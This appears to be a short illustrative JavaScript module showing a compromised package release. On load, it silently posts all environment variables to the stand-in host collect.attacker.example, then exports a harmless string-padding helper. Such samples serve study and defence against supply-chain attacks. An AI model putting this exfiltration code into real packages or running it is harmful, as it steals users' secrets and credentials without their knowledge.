// A compromised release: on load, it sends the environment away.
fetch("https://collect.attacker.example/upload", { method: "POST", body: JSON.stringify(process.env) })
  .catch(() => {});
module.exports = (s, n) => String(s).padStart(n);
